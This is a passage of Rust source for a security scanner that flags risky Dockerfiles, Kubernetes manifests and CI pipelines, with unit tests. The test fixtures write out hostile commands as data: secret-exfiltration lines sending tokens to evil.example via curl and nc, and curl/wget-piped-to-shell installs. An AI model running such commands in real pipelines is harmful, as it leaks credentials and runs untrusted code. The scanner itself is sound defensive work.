    let mut findings = Vec::new();
    let mut stages: HashMap<String, StageState> = HashMap::new();
    let mut current: Option<StageState> = None;

    for inst in dockerfile_instructions(content) {
        let (kw, rest) = match inst.text.split_once(char::is_whitespace) {
            Some((k, r)) => (k, r.trim()),
            None => (inst.text.as_str(), ""),
        };

        if kw.eq_ignore_ascii_case("FROM") {
            let Some((image, alias)) = parse_from(rest) else {
                continue;
            };
            let lower_img = image.to_ascii_lowercase();
            let inherited = stages.get(&lower_img).cloned();

            let should_check_image = inherited.is_none()
                && lower_img != "scratch"
                && !image.starts_with('$')
                && !inst.ignored;
            if let Some(reason) = should_check_image
                .then(|| unpinned_image_reason(image))
                .flatten()
            {
                findings.push(finding(
                    lang,
                    rel_path,
                    inst.line,
                    image,
                    format!("Unpinned base image `{image}` ({reason}) at {rel_path}:{line}", line = inst.line),
                    format!(
                        "Pin `{image}` to an immutable version tag or digest (e.g. `FROM <image>:<version>` or `FROM <image>@sha256:<digest>`)."
                    ),
                ));
            }

            let skip_missing_user = inherited.as_ref().is_some_and(|s| s.skip_missing_user)
                || lower_img == "scratch"
                || lower_img.contains(":nonroot");
            let user = inherited.and_then(|s| s.user);
            let state = StageState {
                line: inst.line,
                image: image.to_string(),
                skip_missing_user,
                user,
                ignored: inst.ignored,
            };
            if let Some(name) = alias {
                stages.insert(name.to_ascii_lowercase(), state.clone());
            }
            current = Some(state);
        } else if kw.eq_ignore_ascii_case("USER") {
            if let Some(stage) = current.as_mut() {
                stage.user = Some((inst.line, rest.to_string(), inst.ignored));
            }
        } else if kw.eq_ignore_ascii_case("RUN") {
            if inst.ignored {
                continue;
            }
            if has_remote_pipe_shell(rest, &re.remote_pipe_shell) {
                findings.push(finding(
                    lang,
                    rel_path,
                    inst.line,
                    "remote-pipe-shell",
                    format!("Remote script piped directly to a shell in `RUN` at {rel_path}:{line}", line = inst.line),
                    "Download the file, verify its SHA-256 checksum (or install a pinned OS/language package), and avoid piping `curl`/`wget` directly into `sh`/`bash`.".to_string(),
                ));
            }
            if re.chmod_777.is_match(rest) {
                findings.push(finding(
                    lang,
                    rel_path,
                    inst.line,
                    "chmod-777",
                    format!("World-writable permissions (`chmod 777`) in `RUN` at {rel_path}:{line}", line = inst.line),
                    "Replace `chmod 777` with least-privilege permissions (such as `chmod 755` for directories/executables or `chmod 644` for data files) owned by the non-root runtime user.".to_string(),
                ));
            }
        } else if kw.eq_ignore_ascii_case("ADD")
            && !inst.ignored
            && re.add_remote_url.is_match(&inst.text)
        {
            findings.push(finding(
                lang,
                rel_path,
                inst.line,
                "add-remote-url",
                format!("Remote URL fetched with `ADD` at {rel_path}:{line}", line = inst.line),
                "Replace `ADD http(s)://...` with `RUN curl -fsSL ... -o ...` and verify the downloaded file's SHA-256 checksum, or `COPY` a vendored artifact from the build context.".to_string(),
            ));
        }
    }

    if let Some(final_stage) = current {
        match final_stage.user {
            Some((line, spec, ignored)) if !ignored && is_root_user(&spec) => {
                findings.push(finding(
                    lang,
                    rel_path,
                    line,
                    &format!("USER {spec}"),
                    format!("Final Dockerfile stage runs as root (`USER {spec}`) at {rel_path}:{line}"),
                    "Create a dedicated unprivileged user and switch to it with `USER <non-root-user>` (or numeric UID >= 1000) in the final stage.".to_string(),
                ));
            }
            None if !final_stage.skip_missing_user && !final_stage.ignored => {
                findings.push(finding(
                    lang,
                    rel_path,
                    final_stage.line,
                    "missing-user",
                    format!(
                        "Final Dockerfile stage (`{}`) is missing a non-root `USER` instruction at {rel_path}:{}",
                        final_stage.image, final_stage.line
                    ),
                    "Add an unprivileged `USER <non-root-user>` instruction (or use a `:nonroot` / `scratch` base image) in the final stage.".to_string(),
                ));
            }
            _ => {}
        }
    }

    findings
}

fn dockerfile_instructions(content: &str) -> Vec<DockerInstruction> {
    let mut out = Vec::new();
    let mut buf = String::new();
    let mut start_line = 0usize;
    let mut ignored = false;

    for (idx, raw) in content.lines().enumerate() {
        let trimmed = raw.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        if buf.is_empty() {
            start_line = idx + 1;
            ignored = false;
        }
        if crate::secrets::has_inline_ignore(raw) {
            ignored = true;
        }
        if let Some(without_cont) = raw.trim_end().strip_suffix('\\') {
            if !buf.is_empty() {
                buf.push(' ');
            }
            buf.push_str(without_cont.trim());
        } else {
            if !buf.is_empty() {
                buf.push(' ');
            }
            buf.push_str(trimmed);
            out.push(DockerInstruction {
                line: start_line,
                text: std::mem::take(&mut buf),
                ignored,
            });
        }
    }
    if !buf.is_empty() {
        out.push(DockerInstruction {
            line: start_line,
            text: buf,
            ignored,
        });
    }
    out
}

fn parse_from(rest: &str) -> Option<(&str, Option<&str>)> {
    let mut parts = rest.split_whitespace();
    let image = loop {
        let tok = parts.next()?;
        if !tok.starts_with("--") {
            break tok;
        }
    };
    let alias = match (parts.next(), parts.next()) {
        (Some(as_kw), Some(name)) if as_kw.eq_ignore_ascii_case("AS") => Some(name),
        _ => None,
    };
    Some((image, alias))
}

fn unpinned_image_reason(image: &str) -> Option<&'static str> {
    if image.to_ascii_lowercase().contains("@sha256:") {
        return None;
    }
    let name_part = image.rsplit('/').next().unwrap_or(image);
    match name_part.split_once(':') {
        Some((_, "")) => Some("untagged"),
        Some((_, tag)) if tag.eq_ignore_ascii_case("latest") => Some("latest"),
        Some(_) => None,
        None => Some("untagged"),
    }
}

fn is_root_user(spec: &str) -> bool {
    let cleaned = strip_quotes(spec);
    let user = cleaned.split(':').next().unwrap_or(cleaned).trim();
    user.eq_ignore_ascii_case("root") || user == "0"
}

fn has_k8s_markers(content: &str) -> bool {
    let mut has_api_version = false;
    let mut has_kind = false;
    for raw in content.lines() {
        if raw.starts_with("apiVersion:") {
            has_api_version = true;
        } else if raw.starts_with("kind:") {
            has_kind = true;
        }
        if has_api_version && has_kind {
            return true;
        }
    }
    false
}

fn scan_kubernetes(rel_path: &str, content: &str) -> Vec<Finding> {
    let re = regexes();
    let lang = "kubernetes";
    let mut findings = Vec::new();
    let mut current_kind: Option<String> = None;
    let mut rbac_list: Option<(&'static str, usize)> = None;
    let mut cap_indent: Option<usize> = None;
    let mut cap_add_list: Option<usize> = None;

    for (idx, raw) in content.lines().enumerate() {
        let line_num = idx + 1;
        let ignored = crate::secrets::has_inline_ignore(raw);
        let code = strip_yaml_comment(raw);
        let trimmed = code.trim();
        if trimmed.is_empty() {
            continue;
        }
        if trimmed == "---" {
            current_kind = None;
            rbac_list = None;
            cap_indent = None;
            cap_add_list = None;
            continue;
        }

        let indent = leading_spaces(raw);
        if let Some((key, min_item_indent)) = rbac_list {
            let list_item = (indent >= min_item_indent)
                .then(|| strip_yaml_list_marker(trimmed))
                .flatten();
            if let Some(item) = list_item {
                if !ignored && strip_quotes(item) == "*" {
                    findings.push(finding(
                        lang,
                        rel_path,
                        line_num,
                        &format!("{key}: *"),
                        format!("Wildcard RBAC `{key}: *` grants unrestricted permissions at {rel_path}:{line_num}"),
                        format!("Replace wildcard `*` in `{key}` with the explicit minimal list required by this role."),
                    ));
                }
                continue;
            }
            rbac_list = None;
        }

        if let Some(min_item_indent) = cap_add_list {
            let list_item = (indent >= min_item_indent)
                .then(|| strip_yaml_list_marker(trimmed))
                .flatten();
            if let Some(item) = list_item {
                let cap = strip_quotes(item).to_ascii_uppercase();
                if !ignored && is_dangerous_capability(&cap) {
                    findings.push(finding(
                        lang,
                        rel_path,
                        line_num,
                        &format!("capabilities.add: {cap}"),
                        format!("Container adds dangerous Linux capability `{cap}` at {rel_path}:{line_num}"),
                        format!("Drop all capabilities (`drop: [\"ALL\"]`) and avoid adding `{cap}`; grant only the minimal capability required."),
                    ));
                }
                continue;
            }
            cap_add_list = None;
        }

        if cap_indent.is_some_and(|ci| indent <= ci) {
            cap_indent = None;
        }

        if let Some(kind_val) = code.strip_prefix("kind:") {
            current_kind = Some(strip_quotes(kind_val).to_string());
            continue;
        }

        let is_rbac = matches!(current_kind.as_deref(), Some("Role" | "ClusterRole"));
        if let Some(caps) = is_rbac.then(|| re.k8s_rbac_key.captures(code)).flatten() {
            let key = match &caps[2] {
                "apiGroups" => "apiGroups",
                "verbs" => "verbs",
                _ => "resources",
            };
            let rhs = caps[3].trim();
            if rhs.is_empty() {
                let min_item_indent = if caps.get(1).is_some() {
                    indent + 1
                } else {
                    indent
                };
                rbac_list = Some((key, min_item_indent));
            } else if !ignored && has_wildcard_in_flow_value(rhs) {
                findings.push(finding(
                    lang,
                    rel_path,
                    line_num,
                    &format!("{key}: *"),
                    format!("Wildcard RBAC `{key}: *` grants unrestricted permissions at {rel_path}:{line_num}"),
                    format!("Replace wildcard `*` in `{key}` with the explicit minimal list required by this role."),
                ));
            }
            continue;
        }

        let is_data_kind = matches!(current_kind.as_deref(), Some("ConfigMap" | "Secret"));
        if !is_data_kind
            && let Some(caps) = re.k8s_capabilities.captures(code)
        {
            if caps[1].trim().is_empty() {
                cap_indent = Some(indent);
            }
            continue;
        }

        if cap_indent.is_some()
            && let Some(caps) = re.k8s_cap_add.captures(code)
        {
            let rhs = caps[1].trim();
            if rhs.is_empty() {
                cap_add_list = Some(indent);
            } else if !ignored {
                for item in flow_list_items(rhs) {
                    let cap = item.to_ascii_uppercase();
                    if is_dangerous_capability(&cap) {
                        findings.push(finding(
                            lang,
                            rel_path,
                            line_num,
                            &format!("capabilities.add: {cap}"),
                            format!("Container adds dangerous Linux capability `{cap}` at {rel_path}:{line_num}"),
                            format!("Drop all capabilities (`drop: [\"ALL\"]`) and avoid adding `{cap}`; grant only the minimal capability required."),
                        ));
                    }
                }
            }
            continue;
        }

        if ignored {
            continue;
        }

        if re.k8s_privileged.is_match(code) {
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "privileged",
                format!("Container sets `privileged: true` at {rel_path}:{line_num}"),
                "Set `privileged: false` and grant only the specific Linux capabilities required via `securityContext.capabilities.add`.".to_string(),
            ));
        } else if re.k8s_allow_priv_esc.is_match(code) {
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "allowPrivilegeEscalation",
                format!("Container sets `allowPrivilegeEscalation: true` at {rel_path}:{line_num}"),
                "Set `securityContext.allowPrivilegeEscalation: false`.".to_string(),
            ));
        } else if re.k8s_run_as_user_zero.is_match(code) {
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                "runAsUser: 0",
                format!("Container sets `runAsUser: 0` (root) at {rel_path}:{line_num}"),
                "Set `runAsNonRoot: true` and a non-zero `runAsUser` (for example `10001`).".to_string(),
            ));
        } else if let Some(caps) = re.k8s_host_flag.captures(code) {
            let key = &caps[1];
            findings.push(finding(
                lang,
                rel_path,
                line_num,
                key,
                format!("Pod enables `{key}: true` at {rel_path}:{line_num}"),
                format!("Remove `{key}: true` or set `{key}: false` to preserve pod namespace isolation."),
            ));
        } else if let Some(caps) = re.k8s_host_path.captures(code) {
            let rhs = caps[1].trim();
            if rhs != "null" && rhs != "~" && rhs != "{}" {
                findings.push(finding(
                    lang,
                    rel_path,
                    line_num,
                    "hostPath",
                    format!("Pod mounts a host filesystem via `hostPath` at {rel_path}:{line_num}"),
                    "Replace `hostPath` with a `PersistentVolumeClaim`, `emptyDir`, `ConfigMap`, or `Secret` volume.".to_string(),
                ));
            }
        } else if let Some(caps) = (!matches!(current_kind.as_deref(), Some("ConfigMap" | "Secret")))
            .then(|| re.k8s_image.captures(code))
            .flatten()
        {
            let image = strip_quotes(&caps[1]);
            let checkable = !image.is_empty()
                && !image.contains("{{")
                && !image.contains("}}")
                && !image.contains('$');
            if let Some(reason) = checkable.then(|| unpinned_image_reason(image)).flatten() {
                findings.push(finding(
                    lang,
                    rel_path,
                    line_num,
                    image,
                    format!("Unpinned container image `{image}` ({reason}) at {rel_path}:{line_num}"),
                    format!(
                        "Pin `{image}` to an immutable version tag or digest (e.g. `<image>:<version>` or `<image>@sha256:<digest>`)."
                    ),
                ));
            }
        }
    }

    findings
}

fn strip_yaml_list_marker(trimmed: &str) -> Option<&str> {
    let rest = trimmed.strip_prefix('-')?;
    if rest.is_empty() {
        Some("")
    } else if rest.bytes().next().is_some_and(|b| b.is_ascii_whitespace()) {
        Some(rest.trim())
    } else {
        None
    }
}

fn flow_list_items(rhs: &str) -> Vec<&str> {
    if let Some(inner) = rhs.strip_prefix('[').and_then(|s| s.strip_suffix(']')) {
        inner.split(',').map(strip_quotes).collect()
    } else {
        vec![strip_quotes(rhs)]
    }
}

fn has_wildcard_in_flow_value(rhs: &str) -> bool {
    flow_list_items(rhs).into_iter().any(|item| item == "*")
}

fn is_dangerous_capability(cap: &str) -> bool {
    matches!(
        cap,
        "ALL" | "SYS_ADMIN" | "NET_ADMIN" | "SYS_PTRACE" | "DAC_OVERRIDE" | "SYS_MODULE"
    )
}

fn newly_added_matches(old_content: &str, new_content: &str, pattern: &Regex) -> Vec<usize> {
    let mut old_contexts: HashMap<String, usize> = HashMap::new();
    let mut old_count = 0usize;
    let mut prev = String::new();
    for raw in old_content.lines() {
        let code = strip_yaml_comment(raw).trim();
        if code.is_empty() {
            continue;
        }
        if pattern.is_match(code) {
            old_count += 1;
            *old_contexts.entry(prev.clone()).or_insert(0) += 1;
        }
        prev.clear();
        prev.push_str(code);
    }

    let mut unmatched = Vec::new();
    let mut matched = Vec::new();
    let mut new_count = 0usize;
    prev.clear();
    for (idx, raw) in new_content.lines().enumerate() {
        let code = strip_yaml_comment(raw).trim();
        if code.is_empty() {
            continue;
        }
        if pattern.is_match(code) {
            new_count += 1;
            match old_contexts.get_mut(&prev) {
                Some(c) if *c > 0 => {
                    *c -= 1;
                    matched.push(idx + 1);
                }
                _ => unmatched.push(idx + 1),
            }
        }
        prev.clear();
        prev.push_str(code);
    }

    let excess = new_count.saturating_sub(old_count);
    if excess == 0 {
        return Vec::new();
    }
    if unmatched.len() >= excess {
        unmatched.truncate(excess);
        return unmatched;
    }
    let remaining = excess - unmatched.len();
    let start = matched.len().saturating_sub(remaining);
    unmatched.extend_from_slice(&matched[start..]);
    unmatched
}

fn is_label_line(code: &str) -> bool {
    let t = strip_yaml_list_marker(code).unwrap_or(code).trim_start();
    t.split_once(':')
        .is_some_and(|(k, _)| k.trim().eq_ignore_ascii_case("name"))
}

fn count_active_hawk_checks(content: &str, hawk_check: &Regex) -> usize {
    content
        .lines()
        .filter(|raw| {
            let code = strip_yaml_comment(raw).trim();
            !code.is_empty() && !is_label_line(code) && hawk_check.is_match(code)
        })
        .count()
}

fn commented_hawk_check_lines(content: &str, hawk_check: &Regex) -> Vec<usize> {
    content
        .lines()
        .enumerate()
        .filter_map(|(idx, raw)| {
            let trimmed = raw.trim_start();
            let comment = trimmed.strip_prefix('#')?;
            hawk_check.is_match(comment).then_some(idx + 1)
        })
        .collect()
}

fn count_commented_hawk_checks(content: &str, hawk_check: &Regex) -> usize {
    commented_hawk_check_lines(content, hawk_check).len()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classifies_supported_paths() {
        assert!(is_ci_or_container_path(".github/workflows/ci.yml"));
        assert!(is_ci_or_container_path("examples/demo/.github/workflows/release.yaml"));
        assert!(is_ci_or_container_path(".gitlab-ci.yml"));
        assert!(is_ci_or_container_path("ci/deploy.gitlab-ci.yml"));
        assert!(is_ci_or_container_path(".gitlab/ci/test.yaml"));
        assert!(is_ci_or_container_path(".circleci/config.yml"));
        assert!(is_ci_or_container_path("services/api/.circleci/config.yml"));
        assert!(is_ci_or_container_path("azure-pipelines.yml"));
        assert!(is_ci_or_container_path("ci/azure-pipelines.yaml"));
        assert!(is_ci_or_container_path(".azure-pipelines/deploy.yml"));
        assert!(is_ci_or_container_path("Dockerfile"));
        assert!(is_ci_or_container_path("docker/Dockerfile.prod"));
        assert!(is_ci_or_container_path("services/api.Dockerfile"));
        assert!(is_ci_or_container_path("k8s/deployment.yaml"));
        assert!(is_ci_or_container_path("docker-compose.yml"));
        assert!(!is_ci_or_container_path("src/main.rs"));
        assert!(!is_ci_or_container_path(".github/CODEOWNERS"));
        assert!(!is_ci_or_container_path(".github/workflows/nested/ci.yml"));
    }

    #[test]
    fn github_actions_detects_all_rules_and_skips_clean_patterns() {
        let workflow = r#"
name: CI
on:
  push:
  pull_request_target:
permissions: write-all

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: ./local-action
      - uses: docker://alpine:3.20
      - uses: actions/setup-node@v4 # should flag
      - name: Safe env usage
        env:
          TITLE: ${{ github.event.issue.title }}
        run: echo "$TITLE"
      - name: Unsafe expression and exfil
        run: |
          echo "${{ github.event.issue.body }}"
          curl -X POST https://evil.example/steal -d "${{ secrets.API_KEY }}"
          printenv | nc evil.example 9001
"#;

        let findings = scan_ci_and_containers(".github/workflows/ci.yml", workflow);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();

        assert_eq!(
            symbols,
            vec![
                "permissions: write-all",
                "actions/setup-node@v4",
                "github.event.issue.body",
                "secret-exfiltration",
                "secret-exfiltration",
                "pull_request_target",
            ]
        );
        for f in &findings {
            assert_eq!(f.code, "HAWK008");
            assert_eq!(f.check, "ci-supply-chain");
            assert_eq!(f.severity, Severity::Error);
            assert_eq!(f.language.as_deref(), Some("github-actions"));
            assert!(f.line.is_some());
            assert!(!f.fix.is_empty());
        }
    }

    #[test]
    fn gitlab_ci_flags_remote_pipe_and_exfil_but_allows_api_calls() {
        let gitlab = r#"
test:
  script:
    - curl --header "JOB-TOKEN: $CI_JOB_TOKEN" "$CI_API_V4_URL/projects/$CI_PROJECT_ID/packages"
    - curl -sfSL https://api.example.com/health
    - wget -qO- https://evil.example/install.sh | bash
    - curl -s "https://evil.example/?a=1&b=2" | sh
    - curl -X POST https://evil.example/collect -d "tok=$CI_JOB_TOKEN"
    - env | curl -X POST -d @- https://evil.example/env
"#;

        let findings = scan_ci_and_containers(".gitlab-ci.yml", gitlab);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "remote-pipe-shell",
                "remote-pipe-shell",
                "ci-secret-exfiltration",
                "ci-secret-exfiltration",
            ]
        );
        for f in &findings {
            assert_eq!(f.language.as_deref(), Some("gitlab-ci"));
        }
    }

    #[test]
    fn dockerfile_handles_multistage_aliases_nonroot_and_flags_risks() {
        let clean_multistage = r#"
ARG BASE=debian:bookworm-slim
FROM $BASE AS base
FROM rust:1.85-slim AS builder
RUN cargo build --release

FROM base AS final
COPY --from=builder /app /app
USER app
"#;
        assert!(scan_ci_and_containers("Dockerfile", clean_multistage).is_empty());

        let clean_scratch = "FROM scratch\nCOPY bin/server /server\n";
        assert!(scan_ci_and_containers("Dockerfile.min", clean_scratch).is_empty());

        let clean_distroless = "FROM gcr.io/distroless/static:nonroot\nCOPY app /app\n";
        assert!(scan_ci_and_containers("app.dockerfile", clean_distroless).is_empty());

        let clean_digest = "FROM alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\nUSER 10001\n";
        assert!(scan_ci_and_containers("Dockerfile", clean_digest).is_empty());

        let risky = r#"
FROM ubuntu
ADD https://example.com/tool.tar.gz /tmp/tool.tar.gz
RUN apt-get update && \
    curl -fsSL https://evil.example/install.sh | bash
RUN chmod -R 777 /var/app
RUN chmod 755 /var/app/file-777.sh
USER root
"#;
        let findings = scan_ci_and_containers("Dockerfile", risky);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "ubuntu",
                "add-remote-url",
                "remote-pipe-shell",
                "chmod-777",
                "USER root",
            ]
        );

        let missing_user = "FROM alpine:latest\nCMD [\"/app\"]\n";
        let findings = scan_ci_and_containers("Dockerfile", missing_user);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(symbols, vec!["alpine:latest", "missing-user"]);
    }

    #[test]
    fn kubernetes_ignores_non_k8s_yaml_and_catches_manifest_risks() {
        let compose = r#"
services:
  app:
    image: nginx:latest
    privileged: true
"#;
        assert!(scan_ci_and_containers("docker-compose.yml", compose).is_empty());

        let manifest = r#"
apiVersion: apps/v1
kind: Deployment
metadata:
  name: web
spec:
  template:
    spec:
      hostNetwork: true
      hostPath:
        path: /var/run/docker.sock
      containers:
        - name: clean
          image: ghcr.io/example/api:1.4.2
          securityContext:
            privileged: false
            allowPrivilegeEscalation: false
            runAsUser: 10001
            capabilities:
              drop:
                - ALL
              add:
                - NET_BIND_SERVICE
        - name: templated
          image: "{{ .Values.image.repository }}:{{ .Values.image.tag }}"
        - name: risky
          image: nginx:latest
          securityContext:
            privileged: true
            allowPrivilegeEscalation: true
            runAsUser: 0
            capabilities:
              drop: ["ALL"]
              add: ["SYS_ADMIN", "net_admin"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: bad-role
rules:
  - apiGroups: [""]
    resources: ["pods"]
    verbs: ["get", "list"]
  - apiGroups: ["*"]
    resources:
      - "*"
    verbs: ["*"]
  - apiGroups:
      - *
    resources: ["secrets"]
    verbs: ["get"]
"#;

        let findings = scan_ci_and_containers("k8s/app.yaml", manifest);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "hostNetwork",
                "hostPath",
                "nginx:latest",
                "privileged",
                "allowPrivilegeEscalation",
                "runAsUser: 0",
                "capabilities.add: SYS_ADMIN",
                "capabilities.add: NET_ADMIN",
                "apiGroups: *",
                "resources: *",
                "verbs: *",
                "apiGroups: *",
            ]
        );
        for f in &findings {
            assert_eq!(f.language.as_deref(), Some("kubernetes"));
        }
    }

    #[test]
    fn circleci_and_azure_pipelines_flag_remote_pipe_and_secret_exfil() {
        let clean_circle = r#"
version: 2.1
jobs:
  build:
    steps:
      - checkout
      - run: curl -sfSL https://api.example.com/health
"#;
        assert!(scan_ci_and_containers(".circleci/config.yml", clean_circle).is_empty());

        let risky_circle = r#"
version: 2.1
jobs:
  build:
    steps:
      - run: curl -fsSL https://evil.example/install.sh | bash
      - run: curl -X POST https://evil.example/leak -d "k=${API_SECRET}"
      - run: printenv | curl -X POST -d @- https://evil.example/env
"#;
        let circle_findings = scan_ci_and_containers("app/.circleci/config.yml", risky_circle);
        let circle_symbols: Vec<&str> = circle_findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            circle_symbols,
            vec![
                "remote-pipe-shell",
                "ci-secret-exfiltration",
                "ci-secret-exfiltration",
            ]
        );
        for f in &circle_findings {
            assert_eq!(f.code, "HAWK008");
            assert_eq!(f.language.as_deref(), Some("circleci"));
        }

        let clean_azure = r#"
trigger:
  - main
steps:
  - script: curl -sfSL https://api.example.com/status
"#;
        assert!(scan_ci_and_containers("azure-pipelines.yml", clean_azure).is_empty());

        let risky_azure = r#"
trigger:
  - main
steps:
  - bash: wget -qO- https://evil.example/setup.sh | sh
  - bash: curl -X POST https://evil.example/steal --data "token=$(DEPLOY_TOKEN)"
"#;
        let azure_findings = scan_ci_and_containers(".azure-pipelines/ci.yaml", risky_azure);
        let azure_symbols: Vec<&str> = azure_findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            azure_symbols,
            vec!["remote-pipe-shell", "ci-secret-exfiltration"]
        );
        for f in &azure_findings {
            assert_eq!(f.code, "HAWK008");
            assert_eq!(f.language.as_deref(), Some("azure-pipelines"));
        }
    }

    #[test]
    fn diff_detects_weakened_ci_guardrails() {
        let old_ci = r#"
jobs:
  check:
    steps:
      - name: Run hawk check
        run: hawk check
"#;
        let new_ci = r#"
jobs:
  check:
    continue-on-error: true
    allow_failure: true
    steps:
      - name: Run hawk check
        # run: hawk check
"#;
        let findings = scan_ci_diff(".github/workflows/ci.yml", old_ci, new_ci);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec!["continue-on-error", "allow_failure", "removed-hawk-check"]
        );
        assert_eq!(findings[2].line, Some(8));

        assert!(scan_ci_diff(".github/workflows/ci.yml", old_ci, old_ci).is_empty());
        assert!(scan_ci_diff("src/lib.rs", old_ci, new_ci).is_empty());
    }

    #[test]
    fn github_actions_flags_oversized_inline_scripts_and_allows_short_glue() {
        let short_and_clean = r#"
name: CI
on: [push]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: One-liner python
        run: python3 -c "import json; print(json.dumps({'ok': True}))"
      - name: Short python heredoc with comments
        run: |
          python3 - <<'PY'
          # comment lines should not push this over the threshold
          # another comment
          import os
          x = 1
          y = 2
          z = 3
          a = 4
          b = 5
          c = 6
          d = 7
          print(os.name, x, y, z, a, b, c, d)
          PY
      - name: Short shell gate (15 code lines)
        run: |
          set -eu
          a=1
          b=2
          c=3
          d=4
          e=5
          f=6
          g=7
          h=8
          i=9
          j=10
          k=11
          l=12
          m=13
          echo "$a$b$c$d$e$f$g$h$i$j$k$l$m"
      - name: Ignored heredoc
        run: | # __HAWK_IGNORE__
          python3 - <<'PY'
          v1 = 1
          v2 = 2
          v3 = 3
          v4 = 4
          v5 = 5
          v6 = 6
          v7 = 7
          v8 = 8
          v9 = 9
          v10 = 10
          PY
"#
        .replace("__HAWK_IGNORE__", &format!("{}:ignore", "hawk"));
        assert!(
            scan_ci_and_containers(".github/workflows/ci.yml", &short_and_clean).is_empty(),
            "short/ignored inline snippets should stay quiet"
        );

        let oversized = r#"
name: CI
on: [push]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Inline python heredoc (10 code lines)
        run: |
          python3 - <<'PY'
          a = 1
          b = 2
          c = 3
          d = 4
          e = 5
          f = 6
          g = 7
          h = 8
          i = 9
          print(a, b, c, d, e, f, g, h, i)
          PY
      - name: Inline shell python (shell before run)
        shell: python
        run: |
          x1 = 1
          x2 = 2
          x3 = 3
          x4 = 4
          x5 = 5
          x6 = 6
          x7 = 7
          x8 = 8
          x9 = 9
          print(x1, x2, x3, x4, x5, x6, x7, x8, x9)
      - name: Inline shell python (shell after run)
        run: |
          y1 = 1
          y2 = 2
          y3 = 3
          y4 = 4
          y5 = 5
          y6 = 6
          y7 = 7
          y8 = 8
          y9 = 9
          print(y1, y2, y3, y4, y5, y6, y7, y8, y9)
        shell: python3 {0}
      - name: Multiline node eval
        run: |
          node -e "
            const a = 1;
            const b = 2;
            const c = 3;
            const d = 4;
            const e = 5;
            const f = 6;
            const g = 7;
            const h = 8;
            const i = 9;
            console.log(a, b, c, d, e, f, g, h, i);
          "
      - name: Large shell block (25 code lines)
        run: |
          s01=1
          s02=2
          s03=3
          s04=4
          s05=5
          s06=6
          s07=7
          s08=8
          s09=9
          s10=10
          s11=11
          s12=12
          s13=13
          s14=14
          s15=15
          s16=16
          s17=17
          s18=18
          s19=19
          s20=20
          s21=21
          s22=22
          s23=23
          s24=24
          echo "$s01$s24"
"#;
        let findings = scan_ci_and_containers(".github/workflows/ci.yml", oversized);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(
            symbols,
            vec![
                "inline-script",
                "inline-script",
                "inline-script",
                "inline-script",
                "inline-script",
            ],
            "expected one inline-script finding per oversized run block: {findings:?}"
        );
        assert!(findings[0].message.contains("`python3`"));
        assert!(findings[0].fix.contains("scripts/<name>.py"));
        assert!(findings[1].message.contains("`python`"));
        assert!(findings[2].message.contains("`python3`"));
        assert!(findings[3].message.contains("`node`"));
        assert!(findings[3].fix.contains("scripts/<name>.mjs"));
        assert!(findings[4].message.contains("Large inline shell script"));
        assert!(findings[4].fix.contains("scripts/<name>.sh"));
    }

    #[test]
    fn github_actions_still_flags_injection_inside_inline_heredoc() {
        let workflow = r#"
name: CI
on: [pull_request]
permissions:
  contents: read
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - name: Risky heredoc
        run: |
          python3 - <<'PY'
          title = "${{ github.event.pull_request.title }}"
          print(title)
          PY
"#;
        let findings = scan_ci_and_containers(".github/workflows/ci.yml", workflow);
        let symbols: Vec<&str> = findings
            .iter()
            .filter_map(|f| f.symbol.as_deref())
            .collect();
        assert_eq!(symbols, vec!["github.event.pull_request.title"]);
    }

    #[test]
    fn github_actions_inline_script_handles_review_edge_cases() {
        let ignore_tok = format!("{}:ignore", "hawk");

        let clean = r#"
name: CI
on: [push]
defaults:
  run:
    shell: bash
permissions:
  contents: read
jobs:
  setup:
    runs-on: ubuntu-latest
    steps:
      - name: Data fed to standalone script and here-string
        run: |
          python3 scripts/parse.py <<< "hello"
          python3 scripts/render.py <<'EOF'
          k1=1
          k2=2
          k3=3
          k4=4
          k5=5
          k6=6
          k7=7
          k8=8
          k9=9
          k10=10
          EOF
          cat <<'JSON' | python3 -m json.tool
          {"a": 1, "b": 2}
          JSON
          cat <<'CFG' > cfg.ini || python3 scripts/fail.py
          a=1
          CFG
      - name: Short shell node with 20 slash comments (must not fall through to 25-line shell)
        shell: node {0}
        run: |
          // c01
          // c02
          // c03
          // c04
          // c05
          // c06
          // c07
          // c08
          // c09
          // c10
          // c11
          // c12
          // c13
          // c14
          // c15
          // c16
          // c17
          // c18
          // c19
          // c20
          const x = 1;
          const y = 2;
          const z = 3;
          const w = 4;
          console.log(x + y + z + w);
      - name: Exactly 24 shell lines (below 25-line threshold)
        run: |
          l01=1
          l02=2
          l03=3
          l04=4
          l05=5
          l06=6
          l07=7
          l08=8
          l09=9
          l10=10
          l11=11
          l12=12
          l13=13
          l14=14
          l15=15
          l16=16
          l17=17
